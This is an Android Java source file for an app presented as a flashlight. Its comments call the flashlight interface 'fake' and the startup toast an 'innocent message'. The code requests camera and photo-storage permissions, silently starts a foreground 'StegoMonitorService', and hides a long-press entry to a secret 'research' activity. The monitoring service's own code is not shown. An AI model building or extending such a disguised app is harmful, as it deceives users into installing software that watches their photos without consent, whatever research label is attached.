package com.example.flashlight;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraManager;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private CameraManager cameraManager;
    private String cameraId;
    private boolean isFlashOn = false;
    private Button btnFlashlight;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        // Initialize fake flashlight UI
        initFlashlightUI();

        // Request permissions
        requestRequiredPermissions();

        // Start the monitoring service
        startStegoMonitor();

        // Show innocent message
        Toast.makeText(this, "Flashlight Ready", Toast.LENGTH_SHORT).show();
    }

    private void initFlashlightUI() {
        btnFlashlight = findViewById(R.id.btn_flashlight);

        cameraManager = (CameraManager) getSystemService(CAMERA_SERVICE);
        try {
            String[] ids = cameraManager.getCameraIdList();
            if (ids.length > 0) {
                cameraId = ids[0];
            }
        } catch (CameraAccessException e) {
            e.printStackTrace();
        }

        btnFlashlight.setOnClickListener(v -> toggleFlashlight());

        // Hidden: Long press reveals research controls
        btnFlashlight.setOnLongClickListener(v -> {
            showResearchStatus();
            return true;
        });
    }

    private void toggleFlashlight() {
        if (cameraId == null) return;
        try {
            isFlashOn = !isFlashOn;
            cameraManager.setTorchMode(cameraId, isFlashOn);
            btnFlashlight.setText(isFlashOn ? R.string.flashlight_off : R.string.flashlight_on);
        } catch (CameraAccessException e) {
            e.printStackTrace();
            Toast.makeText(this, "Flashlight error", Toast.LENGTH_SHORT).show();
        }
    }

    private void requestRequiredPermissions() {
        List<String> permissions = new ArrayList<>();
        permissions.add(Manifest.permission.CAMERA);
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.READ_MEDIA_IMAGES);
            permissions.add(Manifest.permission.POST_NOTIFICATIONS);
        } else {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            if (Build.VERSION.SDK_INT <= Build.VERSION_CODES.Q) {
                permissions.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
            }
        }

        List<String> toRequest = new ArrayList<>();
        for (String perm : permissions) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                toRequest.add(perm);
            }
        }

        if (!toRequest.isEmpty()) {
            ActivityCompat.requestPermissions(this, toRequest.toArray(new String[0]), 100);
        }
    }

    private void startStegoMonitor() {
        Intent serviceIntent = new Intent(this, StegoMonitorService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    private void showResearchStatus() {
        Intent intent = new Intent(this, HiddenActivity.class);
        startActivity(intent);
    }
}